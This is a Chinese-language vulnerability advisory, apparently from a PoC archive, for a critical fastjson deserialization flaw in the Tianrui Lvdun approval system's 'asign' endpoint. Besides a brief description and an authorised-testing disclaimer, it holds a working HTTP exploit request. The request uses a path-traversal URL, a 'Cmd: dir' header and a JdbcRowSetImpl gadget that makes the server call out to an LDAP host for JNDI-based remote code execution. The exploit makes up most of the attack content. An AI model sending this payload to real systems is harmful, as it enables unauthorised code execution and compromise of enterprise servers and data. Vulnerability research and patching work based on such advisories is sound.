---
title: 天锐绿盾审批系统asign存在fastjson反序列化漏洞
cve: ''
severity: 严重
type: 反序列化漏洞
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-08-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9904.html
biupoc_url: https://poc.biu.life/ti/4DKomc6OS2BPKyF_mGmjPMY5V5dSqHIzGcyG8qP48u9PtloyjqQDrFudD3O74r3RsCuvRhZgC1NShOe9UGfT5kkRgOz_PujIpvKrrrvky7lDu7KvJai0AQ
references:
- https://mrxn.net/jswz/trwfe-asign-rce.html
- https://cn-sec.com/archives/4901766.html
- https://ddpoc.com/DVB-2025-9904.html
- https://www.gm7.org/archives/22424
- https://mrxn.net/jswz/trwfe-template-rce.html
- https://cn-sec.com/archives/4852496.html
- https://mrxn.net/jswz/trwfe-editConfigVal-fastjson-rce.html
- https://wiki.shikangsi.com/post/6004/
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
---

# 天锐绿盾审批系统asign存在fastjson反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4DKomc6OS2BPKyF_mGmjPMY5V5dSqHIzGcyG8qP48u9PtloyjqQDrFudD3O74r3RsCuvRhZgC1NShOe9UGfT5kkRgOz_PujIpvKrrrvky7lDu7KvJai0AQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：反序列化漏洞
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-08-13
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统asign存在fastjson反序列化漏洞，此漏洞允许攻击者通过发送恶意构造的 JSON数据，触发服务器端的反序列化操作，从而执行任意代码或进行其他恶意行为。这一安全隐患可能导致数据泄露、系统被攻陷或其他严重后果。为防止安全风险，平台应及时修复该漏洞，并强化输入数据的校验和安全防护措施，以保护用户信息和系统的安全。

## PoC

```http
POST /trwfe/service/../rest/ext/mail/add/asign HTTP/1.1
Host: 
Content-Type: application/json
Cmd: dir

{
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://:8085/uhTHngWw",
    "autoCommit": true
}
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统asign存在fastjson反序列化漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统asign存在fastjson反序列化漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9904.html
- https://mrxn.net/jswz/trwfe-asign-rce.html
- https://cn-sec.com/archives/4901766.html
- https://ddpoc.com/DVB-2025-9904.html
- https://www.gm7.org/archives/22424
- https://mrxn.net/jswz/trwfe-template-rce.html
- https://cn-sec.com/archives/4852496.html
- https://mrxn.net/jswz/trwfe-editConfigVal-fastjson-rce.html
- https://wiki.shikangsi.com/post/6004/
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
